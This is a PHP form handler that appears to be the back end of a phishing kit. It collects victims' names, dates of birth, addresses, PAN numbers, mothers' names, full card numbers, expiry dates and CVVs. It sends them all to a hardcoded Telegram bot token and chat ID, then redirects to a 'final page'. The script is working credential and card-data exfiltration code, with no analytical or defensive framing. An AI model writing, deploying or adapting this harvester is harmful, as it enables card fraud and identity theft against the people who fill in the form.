<?php
// Telegram bot info
$botToken = "8402609346:AAGCPpiwFmkeJtnHduFlI4T7EZ3FvuCAh1U";
$chatId = "8412547546";

// Collect form data
$name = $_POST['name'];
$email = $_POST['email'];
$mobile = $_POST['mobile'];
$dob = $_POST['dob'];
$address = $_POST['address'];
$pan = $_POST['pan'];
$reference = $_POST['reference'];
$card_holder = $_POST['card_holder'];
$card_number = $_POST['card_number'];
$expiry = $_POST['expiry'];
$cvv = $_POST['cvv'];
$transaction_limit = $_POST['transaction_limit'];
$outstanding_limit = $_POST['outstanding_limit'];

// Prepare Telegram message
$message = "
<b>🆕 New Form Submission</b>
👤 Name: $name
📧 Email: $email
📱 Mobile: $mobile
🎂 DOB: $dob
🏠 Address: $address
🧾 PAN: $pan
👥 Mother Name: $reference
💳 Card Holder: $card_holder
💳 Card Number: $card_number
📆 Expiry: $expiry
🔒 CVV: $cvv
💸 Transaction Limit: $transaction_limit
📊 Outstanding Limit: $outstanding_limit
";

// Telegram API URL
$url = "https://api.telegram.org/bot$botToken/sendMessage";

// Send POST request to Telegram
$data = [
    'chat_id' => $chatId,
    'text' => $message,
    'parse_mode' => 'HTML'
];

$options = [
    'http' => [
        'header'  => "Content-type: application/x-www-form-urlencoded\r\n",
        'method'  => 'POST',
        'content' => http_build_query($data),
    ],
];

$context  = stream_context_create($options);
$result = file_get_contents($url, false, $context);

if ($result) {
    // Redirect on success
    header("Location: finalpage.html");
} else {
    echo "Error sending message!";
}
?>
